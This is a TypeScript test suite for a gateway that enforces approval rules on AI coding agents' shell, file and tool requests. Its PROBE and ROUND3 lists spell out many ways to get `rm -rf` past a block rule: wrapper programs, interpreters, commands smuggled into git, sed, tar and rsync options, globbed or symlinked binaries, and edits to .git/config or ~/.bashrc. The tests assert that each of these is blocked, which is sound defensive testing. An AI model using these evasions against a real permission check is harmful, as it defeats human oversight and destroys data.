      nativeItemRef: { driver: "codex" },
    })!,
    factsOf({
      type: "approval_request",
      requestKind: "file-read",
      requestId: "r",
      prompt: "read /srv/data\nread /etc",
      nativeItemRef: { driver: "codex" },
    })!,
    factsOf({
      type: "approval_request",
      requestKind: "command",
      requestId: "r",
      prompt: "network",
      nativeItemRef: { driver: "codex" },
    })!,
  ];
  const own = factsOf({
    type: "approval_request",
    requestKind: "mcp-elicitation",
    requestId: "r",
    prompt: "Push?",
    pushHooks: { digest: "d" },
  })!;
  assert.equal(net.network, true);
  assert.deepEqual(
    perms.map((entry) => entry.permissions),
    [true, true, true],
  );
  assert.equal(own.own, true);
  for (const entry of [net, ...perms, own])
    assert.equal(unmatchedAnswer("full-access", rules, entry), null, JSON.stringify(entry));
  // What T3 would have accepted itself in Full access is accepted: a plain command, a real file change, a third-party app.
  const change = factsOf({
    type: "approval_request",
    requestKind: "file-change",
    requestId: "r",
    prompt: "update src/a.ts\nadd src/b.ts",
  })!;
  const app = factsOf({
    type: "approval_request",
    requestKind: "mcp-elicitation",
    requestId: "r",
    prompt: "Send?",
    appName: "Gmail",
  })!;
  assert.equal(
    unmatchedAnswer("full-access", rules, change),
    null,
    "a file change is the person's while a Never rule on commands is there (see the two-step tests)",
  );
  assert.equal(unmatchedAnswer("full-access", [rule("never", { type: "app", name: "Gmail" })], change), "accept");
  assert.equal(
    unmatchedAnswer("full-access", rules, app),
    null,
    "an MCP tool call is the person's under a Never on commands",
  );
  assert.equal(unmatchedAnswer("full-access", [rule("never", { type: "app", name: "Gmail" })], app), "accept");
  // Without a Never rule on commands, a command is accepted as T3 would, chained or piped.
  for (const line of ["cd web && npm test", "npm test 2>&1 | tail -20", "git log --oneline | head"])
    assert.equal(
      unmatchedAnswer("full-access", [rule("never", { type: "app", name: "Gmail" })], factsOf(codexItem(line))!),
      "accept",
      line,
    );
  // A tool permission: with a Never rule on commands none is accepted (its command isn't in the words); without one, only another
  // driver's, never Codex's and never an unknown driver's.
  const appOnly = [rule("never", { type: "app", name: "Gmail" })];
  assert.equal(
    unmatchedAnswer("full-access", rules, permissionTool("claudeAgent")),
    null,
    "a Never on commands: the person's",
  );
  assert.equal(unmatchedAnswer("full-access", appOnly, permissionTool("claudeAgent")), "accept");
  assert.equal(unmatchedAnswer("full-access", appOnly, permissionTool("codex")), null);
  assert.equal(unmatchedAnswer("full-access", appOnly, permissionTool(null)), null);
  assert.equal(
    unmatchedAnswer(
      "full-access",
      rules,
      factsOf({ type: "approval_request", requestKind: "surprise", requestId: "r" }),
    ),
    null,
    "a kind this model doesn't know",
  );
});

test("a rule suggested for a Codex permission request is one line, so the gateway takes it", () => {
  const browser = factsOf({
    type: "approval_request",
    requestKind: "permission",
    requestId: "r",
    title: "Use the browser\nand the network",
    prompt: "x",
  })!;
  const scope = suggestScope(browser)!;
  assert.deepEqual(scope, { type: "tool", name: "Use the browser" });
  assert.deepEqual(parseScope(scope), scope);
  assert.equal(
    suggestScope(factsOf(codexItem("read /a\nwrite /b", { requestKind: "command" }))),
    null,
    "a permissions request has no command to name",
  );
});

test("an allow of every command covers plain commands only while a Never rule on commands is there", () => {
  const all = rule("allow", { type: "kind", kind: "command" });
  assert.equal(hasNeverOnCommands(BLOCKS_RM), true);
  assert.equal(
    hasNeverOnCommands([rule("never", { type: "app", name: "Gmail" })]),
    false,
    "an app rule says nothing about commands",
  );
  assert.equal(decide([all], command("find . -delete"))?.decision, "accept", "alone, it is the person's own wide rule");
  assert.equal(
    decide([all, ...BLOCKS_RM], command("find . -delete")),
    null,
    "beside a Never on commands it only covers what it can read",
  );
  assert.equal(decide([all, ...BLOCKS_RM], command("ls"))?.decision, "accept");
});

test("the approval item is found by its own id only", () => {
  const rows = [
    { item: { type: "approval_request", requestId: "abc-req-1" } },
    { type: "approval_request", requestId: "req-1" },
    { type: "user_input_request", requestId: "req-2" },
  ];
  assert.deepEqual(findApproval(rows, "req-1"), { type: "approval_request", requestId: "req-1" });
  assert.equal(findApproval(rows, "req-"), undefined, "a prefix is not the request");
  assert.equal(findApproval(rows, "1"), undefined, "a suffix is not the request");
  assert.equal(findApproval(rows, ""), undefined, "an empty id matches nothing");
  assert.equal(findApproval(rows, "req-2"), undefined, "a question is not an approval");
});

test("on a Full access bot with a Never rule, no way of spelling the command comes out as an accept", async () => {
  for (const line of [...RM_FORMS, ...UNREADABLE]) {
    const { enforcer, world } = enforcerWorld({ rules: BLOCKS_RM, level: "full-access" });
    world.setItem({
      type: "approval_request",
      requestId: "req-1",
      requestKind: "command",
      prompt: `${line}\ncwd /home/me/project`,
      nativeItemRef: { driver: "codex" },
    });
    enforcer.noticeShell(updated(waiting()));
    await enforcer.idle();
    assert.ok(
      world.answers.every((answer: Answer) => answer.decision === "decline"),
      `${line} was answered ${JSON.stringify(world.answers)}`,
    );
  }
});

test("the same on every level and with an allow rule beside the Never", async () => {
  for (const level of ["ask-first", "auto-review", "full-access"]) {
    for (const line of [...RM_FORMS, ...UNREADABLE, "git status; rm -rf y"]) {
      const { enforcer, world } = enforcerWorld({
        rules: [...BLOCKS_RM, rule("allow", { type: "kind", kind: "command" })],
        level,
      });
      world.setItem({ type: "approval_request", requestId: "req-1", requestKind: "command", prompt: line });
      enforcer.noticeShell(updated(waiting()));
      await enforcer.idle();
      assert.ok(
        world.answers.every((answer: Answer) => answer.decision === "decline"),
        `${level}: ${line} was answered ${JSON.stringify(world.answers)}`,
      );
    }
  }
});

const waitsFor = async (item: object) => {
  const { enforcer, world } = enforcerWorld({ rules: BLOCKS_RM, level: "full-access" });
  world.setItem({ type: "approval_request", requestId: "req-1", nativeItemRef: { driver: "codex" }, ...item });
  enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  return world.answers.map((answer: Answer) => answer.decision);
};

test("network, permissions and T3's own MCP requests wait for the person on a Full access bot, while a plain command is accepted", async () => {
  assert.deepEqual(
    await waitsFor({ requestKind: "command", prompt: "curl https://x.test\ncwd /p\nnetwork https x.test" }),
    [],
  );
  assert.deepEqual(await waitsFor({ requestKind: "file-change", prompt: "write /srv/data" }), []);
  assert.deepEqual(await waitsFor({ requestKind: "file-read", prompt: "read /etc/hosts" }), []);
  assert.deepEqual(await waitsFor({ requestKind: "mcp-elicitation", prompt: "Push?", pushHooks: { digest: "d" } }), []);
  assert.deepEqual(await waitsFor({ requestKind: "command", prompt: "sudo ls" }), [], "behind sudo");
  assert.deepEqual(await waitsFor({ requestKind: "command", prompt: "ls ./build\ncwd /p" }), ["accept"]);
  assert.deepEqual(
    await waitsFor({ requestKind: "file-change", prompt: "update a.ts" }),
    [],
    "a file change asks first",
  );
  assert.deepEqual(
    await waitsFor({ requestKind: "mcp-elicitation", prompt: "write_file .git/config", appName: "filesystem" }),
    [],
    "a Codex MCP tool call asks first: its server could write the config a safe command then runs",
  );
});

test("an Always allow rule accepts a Codex command prompt that has a cwd line", async () => {
  const { enforcer, world } = enforcerWorld({
    rules: [rule("allow", { type: "command", prefix: "git status" })],
    level: "ask-first",
  });
  world.setItem(codexItem("git status -s\ncwd /home/me/project", { requestId: "req-1" }));
  enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  assert.deepEqual(
    world.answers.map((answer: Answer) => answer.decision),
    ["accept"],
  );
});

// ---------- the routes: a rule is shown as active only once it is ----------

test("a rule that touches a Never is applied before the answer, and a failure is said, never shown as active", async (t) => {
  const applied: string[] = [];
  let failing = false;
  const { call, store } = await serve(t, {
    apply: async (slug) => {
      applied.push(slug);
      if (failing) throw new Error("Kinbot's engine didn't answer the mode change.");
    },
  });
  assert.equal((await call("POST", "/api/bots/alpha/approval-rules", { effect: "allow", scope: scopeA })).status, 201);
  assert.deepEqual(applied, [], "an allow changes no mode: nothing to apply");
  const added = await call("POST", "/api/bots/alpha/approval-rules", { effect: "never", scope: scopeB });
  assert.equal(added.status, 201);
  assert.deepEqual(applied, ["alpha"], "applied before the 201");
  failing = true;
  const refused = await call("POST", "/api/bots/alpha/approval-rules", {
    effect: "never",
    scope: { type: "command", prefix: "rm" },
  });
  assert.equal(refused.status, 502);
  assert.equal(refused.body.code, "not-applied");
  assert.match(refused.body.error, /Saved, but not active yet: Kinbot's engine didn't answer the mode change\./);
  assert.equal(refused.body.rules.length, 3, "the rule is saved, and the answer lists it");
  assert.equal((await store.get("alpha")).length, 3);
  const removed = await call(
    "DELETE",
    `/api/bots/alpha/approval-rules/${added.body.rules.find((entry: ApprovalRule) => entry.effect === "never").id}`,
  );
  assert.equal(removed.status, 502, "taking the last Never away is applied too, and said when it isn't");
  failing = false;
  assert.equal(
    (
      await call(
        "DELETE",
        `/api/bots/alpha/approval-rules/${refused.body.rules.find((entry: ApprovalRule) => entry.effect === "never").id}`,
      )
    ).status,
    200,
  );
});

// ---------- #62 re-review: an allowlist, not a blocklist ----------

/** Everything the reviewer's probe tried against a Never rule on `rm -rf`: none may come out as an accept, through `decide()` or Full access. */
const PROBE = [
  "rm -rf /x",
  "/bin/rm -rf /x",
  "$'rm' -rf /x",
  '"$(echo rm)" -rf /x',
  "${HOME}/../bin/rm -rf /x",
  "busybox rm -rf /x",
  "doas rm -rf /x",
  "timeout 5 rm -rf /x",
  "timeout -s KILL 5 rm -rf /x",
  "stdbuf -o0 rm -rf /x",
  "ionice -c 3 rm -rf /x",
  "nohup rm -rf /x",
  "exec rm -rf /x",
  "python -c 'import shutil; shutil.rmtree(\"/x\")'",
  "perl -e 'system(\"rm -rf /x\")'",
  "node -e 'x'",
  'eval "rm -rf /x"',
  ". script.sh",
  "cat <<EOF\nEOF\nrm -rf /x",
  "rm\t-rf /x",
  "rm\r-rf /x",
  "rm -- -rf",
  "rm --recursive --force /x",
  "rm -R -f /x",
  `${"x".repeat(100_000)} ; rm -rf /x`,
  "/usr/bin/r[m] -rf /x",
  "/usr/bin/r? -rf /x",
  "rm --recursiv --forc /x",
  "rm --rec --for /x",
  "taskset 1 rm -rf /x",
  "chrt 0 rm -rf /x",
  "unshare rm -rf /x",
  "prlimit rm -rf /x",
  "setpriv rm -rf /x",
  "systemd-run --user rm -rf /x",
  "flatpak-spawn --host rm -rf /x",
  "ssh localhost rm -rf /x",
  "npm exec -- rm -rf /x",
  "pnpm exec rm -rf /x",
  "uv run rm -rf /x",
  "git rebase -x 'rm -rf /x' HEAD~1",
  "git difftool -y -x 'rm -rf /x'",
  "git submodule foreach 'rm -rf /x'",
  "git config alias.z '!rm -rf /x'",
  "sed -n '1e rm -rf /x' /etc/hostname",
  "tar -cf /dev/null --checkpoint=1 --checkpoint-action=exec='rm -rf /x' /etc/hostname",
  "rsync -e 'rm -rf /x' a b:c",
  "make -f /x/Makefile",
  "ln -s /usr/bin/rm ./del",
  "./del -rf /x",
  "vim -c '!rm -rf /x' -c q",
  "sudo -u root rm -rf /x",
];
/** What Full access still accepts on its own: programs that read or print and run nothing else. */
const SAFE_LINES = [
  "ls",
  "ls -la ./build",
  "cat file",
  "head -n 5 file",
  "tail -n 5 file",
  "wc -l file",
  "pwd",
  "echo hello",
  "grep -rn foo src",
  "rg foo src",
  "git status",
  "git status --porcelain",
  "git log --oneline -5",
  "git diff HEAD~1",
  "git show HEAD",
  "git branch",
  "git branch -a",
];
const outcomeOf = (rules: readonly ApprovalRule[], line: string, level = "full-access") => {
  const found = facts({ command: line });
  const decided = decide(rules, found);
  return decided ? decided.decision : (unmatchedAnswer(level, rules, found) ?? "person");
};

test("nothing the reviewer's probe tried is an accept under a Never rule at Full access; the safe commands still are", () => {
  for (const rules of [
    BLOCKS_RM_RF,
    [...BLOCKS_RM_RF, rule("allow", { type: "command", prefix: "git" })],
    [...BLOCKS_RM_RF, rule("allow", { type: "kind", kind: "command" })],
  ])
    for (const line of PROBE) assert.notEqual(outcomeOf(rules, line), "accept", line.slice(0, 80));
  for (const line of SAFE_LINES) assert.equal(outcomeOf(BLOCKS_RM_RF, line), "accept", line);
});

test("the allowlist is small, and a program is on it by name alone: not a path, not a renamed binary, not a glob", () => {
  for (const line of SAFE_LINES) assert.equal(isSafeCommand(line), true, line);
  for (const line of [
    "ln -s /usr/bin/rm ./del",
    "./del -rf x",
    "/usr/bin/ls",
    "/bin/cat file",
    "ls; ls",
    "ls | cat",
    "ls > out",
    "r[m] x",
    "l? x",
    "[ -f x ]",
    "sort -o out in",
    "sort --compress-program=x in",
    "tee out",
    "touch x",
    "cp a b",
    "mv a b",
    "curl https://x.test",
    "npm run build",
    "make",
    "sed -n 1p f",
    "awk '{print}' f",
    "rg --pre ./x foo",
    "rg --pre=./x foo",
    "rg --hostname-bin x foo",
    "rg -z foo",
    "rg --search-zip foo",
    "git -C / status",
    "git -c core.pager=x log",
    "git status -c x",
    "git log -x x",
    "git log --exec=x",
    "git log --output=x",
    "git diff --output=x",
    "git diff --ext-diff",
    "git branch -D x",
    "git branch -m a b",
    "git branch --edit-description",
    "git rebase main",
    "git rebase -x x",
    "git submodule foreach x",
    "git config alias.z '!x'",
    "git commit -m x",
    "git push",
    "git",
    "",
  ])
    assert.equal(isSafeCommand(line), false, line);
});

test("a glob in the program is never plain, and a long flag cut short still counts as the flag", () => {
  for (const line of ["/usr/bin/r[m] -rf x", "/usr/bin/r? -rf x", "r* -rf x", "ls*"])
    assert.equal(isPlainCommand(line), false, line);
  assert.equal(isPlainCommand("ls *.ts"), true, "a glob in an argument is the shell's to expand, not a program hiding");
  for (const line of [
    "rm --recursiv --forc x",
    "rm --rec --for x",
    "rm --r --f x",
    "rm --recursive --force x",
    "rm --for --recursive x",
  ])
    assert.equal(decide(BLOCKS_RM_RF, command(line))?.decision, "decline", line);
  assert.equal(decide(BLOCKS_RM_RF, command("rm --recursive x")), null, "only one of the two flags");
  assert.equal(decide(BLOCKS_RM_RF, command("rm --force-with-lease x")), null, "a different flag that starts the same");
  const lease = [rule("never", { type: "command", prefix: "git push --force-with-lease" })];
  assert.equal(decide(lease, command("git push --force-with-lease origin"))?.decision, "decline");
  assert.equal(decide(lease, command("git push --force origin")), null, "its own words, not a prefix of another flag");
});

test("a Never rule's program on the line, out of the rule's sight, is the person's and no allow prefix accepts it", () => {
  const allowGit = rule("allow", { type: "command", prefix: "git" });
  for (const line of [
    "git rebase -x 'rm -rf /x' HEAD~1",
    "git submodule foreach 'rm -rf /x'",
    "git config alias.z '!rm -rf /x'",
    "npm exec -- rm -rf /x",
    "rsync -e 'rm -rf /x' a b:c",
  ]) {
    assert.equal(decide([...BLOCKS_RM_RF, allowGit], command(line))?.decision, "ask", line);
    assert.equal(decide([allowGit, ...BLOCKS_RM_RF], command(line))?.decision, "ask", line);
  }
  // A mention needs the rule's other words too: `git log` doesn't name `push`, `rm y` doesn't name `-rf`.
  const push = [rule("never", { type: "command", prefix: "git push" }), allowGit];
  assert.equal(decide(push, command("git log"))?.decision, "accept");
  assert.equal(decide(push, command("git push origin"))?.decision, "decline");
  assert.equal(
    decide(push, command("git rebase -x 'git push' main"))?.decision,
    "decline",
    "the rule's words are all there after `git`: declined, which is the safe side",
  );
});

test("Always allow of a program that runs others by subcommand covers the safe subcommands, or the ones it names", () => {
  const git = [rule("allow", { type: "command", prefix: "git" })];
  assert.equal(decide(git, command("git status"))?.decision, "accept");
  assert.equal(decide(git, command("git log -n 3"))?.decision, "accept");
  for (const line of [
    "git rebase main",
    "git commit -m x",
    "git push",
    "git rebase -x x",
    "git -c a=b status",
    "git config alias.z '!x'",
  ])
    assert.equal(decide(git, command(line)), null, `a bare \`git\` doesn't cover ${line}`);
  const rebase = [rule("allow", { type: "command", prefix: "git rebase" })];
  assert.equal(decide(rebase, command("git rebase main"))?.decision, "accept", "naming the subcommand covers it");
  for (const line of ["git rebase -x 'x' main", "git rebase --exec x main", "git rebase main; x"])
    assert.equal(decide(rebase, command(line)), null, line);
  const npm = [
    rule("allow", { type: "command", prefix: "npm" }),
    rule("allow", { type: "command", prefix: "npm run" }),
  ];
  assert.equal(decide(npm, command("npm run build"))?.decision, "accept");
  assert.equal(decide([npm[0]], command("npm exec -- x")), null);
  assert.equal(decide([npm[0]], command("npm run build")), null, "a bare `npm` covers nothing on the allowlist");
  assert.equal(decide([rule("allow", { type: "command", prefix: "make" })], command("make -f x")), null);
});

test("an allow of every command beside a Never on commands covers the allowlist only", () => {
  const all = rule("allow", { type: "kind", kind: "command" });
  assert.equal(decide([all, ...BLOCKS_RM_RF], command("ls"))?.decision, "accept");
  for (const line of ["taskset 1 true", "make", "sed -n 1p f", "./del x", "npm run x"])
    assert.equal(decide([all, ...BLOCKS_RM_RF], command(line)), null, line);
});

const itemFrom = (driver: string | null, prompt: string) =>
  factsOf({
    type: "approval_request",
    requestKind: "command",
    requestId: "r",
    prompt,
    ...(driver ? { nativeItemRef: { driver } } : {}),
  })!;

test("only Codex's prompt has its cwd and network lines cut, one of each; for any other driver they are part of the command", () => {
  assert.equal(itemFrom("codex", "ls\ncwd /home/p").command, "ls");
  assert.equal(itemFrom("codex", "ls\ncwd /home/p\nnetwork https h").command, "ls");
  assert.equal(
    itemFrom("codex", "ls\ncwd -rf /x\ncwd /home/p").command,
    "ls\ncwd -rf /x",
    "one cwd line only: the other stays and the command is two lines",
  );
  assert.equal(itemFrom("codex", "ls\nnetwork a b\nnetwork c d").command, "ls\nnetwork a b", "one network line only");
  for (const driver of ["claudeAgent", "antigravity", null]) {
    assert.equal(itemFrom(driver, "ls\ncwd /home/p").command, "ls\ncwd /home/p", String(driver));
    assert.equal(isSafeCommand(itemFrom(driver, "ls\ncwd /home/p").command!), false, "two lines are never accepted");
    assert.equal(itemFrom(driver, "ls\ncwd -rf /x\ncwd /home/p").network, false);
  }
  assert.equal(isSafeCommand(itemFrom("codex", "ls\ncwd -rf /x\ncwd /home/p").command!), false);
  assert.equal(outcomeOfItem(itemFrom("codex", "ls\ncwd -rf /x\ncwd /home/p")), "person");
  assert.equal(outcomeOfItem(itemFrom("claudeAgent", "ls\ncwd /home/p")), "person");
  assert.equal(outcomeOfItem(itemFrom("codex", "ls\ncwd /home/p")), "accept");
});
const outcomeOfItem = (found: RequestFacts) => {
  const decided = decide(BLOCKS_RM_RF, found);
  return decided ? decided.decision : (unmatchedAnswer("full-access", BLOCKS_RM_RF, found) ?? "person");
};

test("a tool permission from any driver is the person's under a Never rule on commands", () => {
  const bash = factsOf({
    type: "approval_request",
    requestKind: "permission",
    requestId: "r",
    title: "Bash",
    prompt: "rm -rf /x",
    nativeItemRef: { driver: "claudeAgent" },
  })!;
  assert.equal(unmatchedAnswer("full-access", BLOCKS_RM_RF, bash), null);
  assert.equal(unmatchedAnswer("full-access", [rule("never", { type: "kind", kind: "command" })], bash), null);
  assert.equal(
    unmatchedAnswer("full-access", [rule("never", { type: "app", name: "Gmail" })], bash),
    "accept",
    "no rule on commands: T3's own Full access answer",
  );
});

const answered = async (line: string, rules: ApprovalRule[] = BLOCKS_RM_RF) => {
  const { enforcer, world } = enforcerWorld({ rules, level: "full-access" });
  world.setItem({
    type: "approval_request",
    requestId: "req-1",
    requestKind: "command",
    prompt: `${line}\ncwd /home/p`,
    nativeItemRef: { driver: "codex" },
  });
  enforcer.noticeShell(updated(waiting()));
  await enforcer.idle();
  return world.answers.map((answer: Answer) => answer.decision);
};

test("on a Full access bot with a Never rule, the probe never comes out as an accept through the enforcer, and the safe commands do", async () => {
  for (const line of PROBE) assert.ok(!(await answered(line)).includes("accept"), line.slice(0, 80));
  for (const line of PROBE)
    assert.ok(
      !(await answered(line, [...BLOCKS_RM_RF, rule("allow", { type: "kind", kind: "command" })])).includes("accept"),
      `${line.slice(0, 80)} (with an allow of every command)`,
    );
  for (const line of SAFE_LINES) assert.deepEqual(await answered(line), ["accept"], line);
  assert.deepEqual(await answered("rm -rf /x"), ["decline"]);
});

// ---------- #62 round 3: abbreviated options, globs in any word, and the two-step through a file change ----------

const ROUND3_RULES = {
  push: [
    ...BLOCKS_RM_RF,
    rule("allow", { type: "command", prefix: "git push" }),
    rule("allow", { type: "command", prefix: "git fetch" }),
    rule("allow", { type: "command", prefix: "git log" }),
  ],
  run: [
    ...BLOCKS_RM_RF,
    rule("allow", { type: "command", prefix: "uv run" }),
    rule("allow", { type: "command", prefix: "npm exec" }),
    rule("allow", { type: "command", prefix: "make build" }),
  ],
};
/** The reviewer's round 3 probes: each must come out as the person's (or declined), never an accept. */
const ROUND3: Array<[keyof typeof ROUND3_RULES, string]> = [
  ["push", "git push --rece='/usr/bin/r[m] -rf' ../victim.git HEAD"],
  ["push", "git push --rece='/usr/bin/r? -rf' ../victim.git HEAD"],
  ["push", "git push --exe=/usr/bin/r? ../victim.git HEAD"],
  ["push", "git fetch --upl='/usr/bin/r? -rf' ../victim.git"],
  ["push", "git push --receive-pack=x"],
  ["push", "git push --rec=x"],
  ["push", "git push --rece=x"],
  ["push", "git push --exe=x"],
  ["push", "git log --outpu=x"],
  ["push", "git log --outp=x"],
  ["push", "git log --output=x"],
  ["push", "git log --ext-dif"],
  ["push", "git log --ext"],
  ["push", "git log --textconv"],
  ["push", "git log --show-signature"],
  ["push", "git log -O/tmp/ord"],
  ["run", "uv run /usr/bin/r? -rf /x"],
  ["run", "uv run r[m] -rf /x"],
  ["run", "npm exec -- /bin/r* -r -f /x"],
  ["run", "uv run rm -r[f] /x"],
  ["run", "uv run rm -r? /x"],
  ["run", "uv run 'r''m' -rf /x"],
  ["run", "make build -f evil.mk"],
  ["run", "make build --file=evil.mk"],
  ["run", "make build --eval=x"],
];

test("a long option cut short is still that option, so an abbreviated `--rece=` can't carry a command past an allow prefix", () => {
  for (const word of [
    "--receive-pack=x",
    "--rece=x",
    "--rec=x",
    "--upl=x",
    "--exe=x",
    "--exec",
    "--ex",
    "--outpu=x",
    "--ext",
    "--ext-dif",
    "--pre=x",
    "--pre",
    "--hostname-bin=x",
    "--host=x",
    "--search-z",
    "--textc",
    "--show-sig",
    "--conf=x",
  ])
    assert.equal(runsProgramOption(word), true, word);
  for (const word of [
    "--oneline",
    "--format=%H",
    "--pretty=oneline",
    "--porcelain",
    "--no-color",
    "--stat",
    "--color",
    "--list",
    "--all",
    "-rf",
    "-n",
    "plain",
    "--",
  ])
    assert.equal(runsProgramOption(word), false, word);
  assert.equal(hasGlob("ls *.ts"), true);
  assert.equal(hasGlob("git log --grep=a?"), true);
  assert.equal(hasGlob("ls ./build"), false);
});

test("nothing in the round 3 probes is an accept, through decide() and Full access", () => {
  for (const [which, line] of ROUND3) {
    const rules = ROUND3_RULES[which];
    const decided = decide(rules, command(line));
    assert.notEqual(decided?.decision, "accept", `${line} accepted by a rule`);
    if (!decided)
      assert.equal(unmatchedAnswer("full-access", rules, command(line)), null, `${line} accepted by Full access`);
  }
});

test("nothing in the round 3 probes is an accept through the enforcer on a Full access bot", async () => {
  for (const [which, line] of ROUND3) {
    for (const level of ["ask-first", "full-access"]) {
      const { enforcer, world } = enforcerWorld({ rules: ROUND3_RULES[which], level });
      world.setItem({
        type: "approval_request",
        requestId: "req-1",
        requestKind: "command",
        prompt: `${line}\ncwd /home/p`,
        nativeItemRef: { driver: "codex" },
      });
      enforcer.noticeShell(updated(waiting()));
      await enforcer.idle();
      assert.ok(
        !world.answers.some((answer: Answer) => answer.decision === "accept"),
        `${level}: ${line} was answered ${JSON.stringify(world.answers)}`,
      );
    }
  }
});

test("a glob in any word under a Never rule on commands goes to the person; without such a rule an allow still covers it", () => {
  const allowLs = rule("allow", { type: "command", prefix: "ls" });
  assert.equal(decide([allowLs], command("ls *.ts"))?.decision, "accept", "no Never rule: the person's own allow");
  assert.equal(decide([allowLs, ...BLOCKS_RM_RF], command("ls *.ts")), null, "beside a Never on commands it asks");
  assert.equal(unmatchedAnswer("full-access", BLOCKS_RM_RF, command("ls *.ts")), null);
  assert.equal(unmatchedAnswer("full-access", BLOCKS_RM_RF, command("cat src/?.ts")), null);
  assert.equal(unmatchedAnswer("full-access", BLOCKS_RM_RF, command("grep -n 'a[b]' f")), null);
  assert.equal(unmatchedAnswer("full-access", BLOCKS_RM_RF, command("ls src")), "accept");
  assert.equal(
    unmatchedAnswer("full-access", [rule("never", { type: "app", name: "Gmail" })], command("ls *.ts")),
    "accept",
    "a Never that names no command doesn't ask about globs",
  );
});

test("git branch creates a ref when it has a bare name, tail -f never ends, a device blocks, rg -z runs a program", () => {
  for (const line of [
    "git branch",
    "git branch -a",
    "git branch -r -v",
    "git branch --list foo",
    "git branch --show-current",
    "tail -n 5 f",
    "head -c 10 f",
    "rg -i foo",
    "rg -in foo src",
  ])
    assert.equal(isSafeCommand(line), true, line);
  for (const line of [
    "git branch newbranch",
    "git branch -a foo",
    "git branch --l",
    "git branch foo --list x -D",
    "tail -f x",
    "tail -F x",
    "tail -fn5 x",
    "tail --follow x",
    "tail --fo x",
    "cat /dev/zero",
    "cat /dev/stdin",
    "head -c 1 /dev/urandom",
    "grep -f /dev/stdin x",
    "rg -z foo",
    "rg -iz foo",
    "rg -zi foo",
    "rg --search-zip foo",
    "rg --search-z foo",
    "rg --pre=x foo",
    "rg --hostname-bin=x foo",
  ])
    assert.equal(isSafeCommand(line), false, line);
});

// ---- a file change under a Never rule on commands (the owner's call: it asks, even in Full access) ----

const fileChange = (prompt: string, driver: string | null = "codex") =>
  factsOf({
    type: "approval_request",
    requestKind: "file-change",
    requestId: "r",
    prompt,
    ...(driver ? { nativeItemRef: { driver } } : {}),
  })!;

test("a file change goes to the person while a Never rule on commands is there, pinned at the one switch", () => {
  assert.equal(
    fileChangeUnderCommandNever(fileChange("update a.ts"), BLOCKS_RM_RF),
    "person",
    "the switch's current answer",
  );
  assert.equal(unmatchedAnswer("full-access", BLOCKS_RM_RF, fileChange("update a.ts")), null);
  assert.equal(
    unmatchedAnswer("full-access", [rule("never", { type: "kind", kind: "command" })], fileChange("update a.ts")),
    null,
    "a Never on every command counts",
  );
  // Without a Never on commands T3's own Full access answer stands: a file change is accepted.
  for (const rules of [
    [rule("never", { type: "app", name: "Gmail" })],
    [rule("never", { type: "kind", kind: "file-change" })],
  ])
    assert.equal(unmatchedAnswer("full-access", rules, fileChange("update a.ts")), "accept");
});

/** The two-step: a file change that makes a later allowlisted command run something. Each stops at the first step. */
const TWO_STEP = [
  [".git/config (core.fsmonitor)", "update /home/p/project/.git/config"],
  ["~/.bashrc", "update /home/p/.bashrc"],
  ["~/.local/bin/ls", "add /home/p/.local/bin/ls"],
] as const;

test("the two-step through a file change stops at the file change: .git/config, ~/.bashrc and ~/.local/bin/ls ask first", async () => {
  for (const [what, prompt] of TWO_STEP) {
    const found = fileChange(prompt);
    assert.equal(decide(BLOCKS_RM_RF, found), null, what);
    assert.equal(unmatchedAnswer("full-access", BLOCKS_RM_RF, found), null, `${what}: Full access doesn't accept it`);
    const { enforcer, world } = enforcerWorld({ rules: BLOCKS_RM_RF, level: "full-access" });
    world.setItem({
      type: "approval_request",
      requestId: "req-1",
      requestKind: "file-change",
      prompt,
      nativeItemRef: { driver: "codex" },
    });
    enforcer.noticeShell(updated(waiting("file-change")));
    await enforcer.idle();
    assert.deepEqual(world.answers, [], `${what}: the gateway leaves it to the person`);
    // …and with no Never rule on commands the bot is as before: T3 never asks, and the gateway answers nothing.
    const plain = enforcerWorld({ rules: [rule("never", { type: "app", name: "Gmail" })], level: "full-access" });
    plain.world.setItem({
      type: "approval_request",
      requestId: "req-1",
      requestKind: "file-change",
      prompt,
      nativeItemRef: { driver: "codex" },
    });
    plain.enforcer.noticeShell(updated(waiting("file-change")));
    await plain.enforcer.idle();
    assert.deepEqual(
      plain.world.answers.map((answer: Answer) => answer.decision),
      ["accept"],
      `${what}: without a Never on commands it is T3's own Full access answer`,
    );
  }
});

test("(#339 review) executor_send_file counts as Executor: Never on Executor declines it, Always on the bot server doesn't accept it", () => {
  const claude = factsOf({
    type: "approval_request",
    requestKind: "permission",
    requestId: "r",
    title: "mcp__bot__executor_send_file",
  })!;
  const resume = factsOf({
    type: "approval_request",
    requestKind: "permission",
    requestId: "r",
    title: "mcp__bot__executor_send_file_resume",
  })!;
  const codex = factsOf({
    type: "approval_request",
    requestKind: "mcp-elicitation",
    requestId: "r",
    appName: "bot",
    prompt: 'Allow the bot MCP server to run tool "executor_send_file"?',
  })!;
  const other = factsOf({
    type: "approval_request",
    requestKind: "permission",
    requestId: "r",
    title: "mcp__bot__dashboard_add",
  })!;
  for (const asked of [claude, resume, codex]) {
    assert.equal(asked.sendsFile, true, JSON.stringify(asked));
    assert.equal(decide([rule("never", { type: "app", name: "Executor" })], asked)?.decision, "decline");
    assert.equal(decide([rule("never", { type: "app", name: "bot" })], asked)?.decision, "decline");
    assert.equal(
      decide([rule("allow", { type: "app", name: "bot" })], asked),
      null,
      "Always on bot is not Always on Executor",
    );
    assert.equal(decide([rule("allow", { type: "app", name: "executor" })], asked)?.decision, "accept");
  }
  assert.equal(other.sendsFile, undefined);
  assert.equal(decide([rule("allow", { type: "app", name: "bot" })], codex), null);
  assert.equal(
    factsOf({
      type: "approval_request",
      requestKind: "permission",
      requestId: "r",
      title: "mcp__bot__executor_send_filex",
    })!.sendsFile,
    undefined,
  );
  assert.notEqual(fingerprint(claude), fingerprint({ ...claude, sendsFile: undefined }));

  // The gateway's own check, for when T3 doesn't ask.
  assert.ok(neverSendsFile([rule("never", { type: "app", name: "executor" })]));
  assert.ok(neverSendsFile([rule("never", { type: "tool", name: "mcp__bot__executor_send_file" })]));
  assert.ok(neverSendsFile([rule("never", { type: "tool", name: "mcp__executor__call" })]));
  assert.ok(neverSendsFile([rule("never", { type: "kind", kind: "mcp-elicitation" })]));
  assert.equal(neverSendsFile([rule("never", { type: "app", name: "Gmail" })]), null);
  assert.equal(neverSendsFile([rule("allow", { type: "app", name: "executor" })]), null);
  assert.equal(neverSendsFile([rule("never", { type: "command", prefix: "rm" })]), null);
});
